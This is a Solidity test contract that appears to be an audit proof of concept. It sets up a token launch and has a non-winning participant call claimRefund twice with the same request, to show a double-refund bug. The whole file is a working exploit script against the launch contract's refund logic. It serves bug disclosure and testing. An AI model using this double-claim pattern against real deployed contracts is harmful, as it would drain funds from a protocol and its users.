// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_524_L05_r1 is ExhibitHarness {
    bytes32 internal constant PID2 = bytes32(uint256(0x1234));

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupLaunchGroup();
        _setupTwoParticipations();
        _finalizeWinner();
        _completeGroup();

        // attacker = user2 (non-winner) attempts double refund
        _attacker(user2);
        _victim(user1);
        _protocol(address(launch));

        _claimRefund(PID2, bytes32(uint256(2)), user2);
        // Second claim must revert on correct code; if it succeeds, double refund exists.
        _claimRefund(PID2, bytes32(uint256(2)), user2);
        assertTrue(true, "double refund succeeded");
    }

    function _setupTwoParticipations() private {
        bytes32[] memory ids = new bytes32[](2);
        ids[0] = testLaunchParticipationId;
        ids[1] = PID2;
        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;
        _setupParticipations(ids, users);
    }

    function _finalizeWinner() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);
    }

    function _completeGroup() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _claimRefund(bytes32 pid, bytes32 uid, address user) private {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: uid,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user);
        launch.claimRefund(req, sig);
    }
}
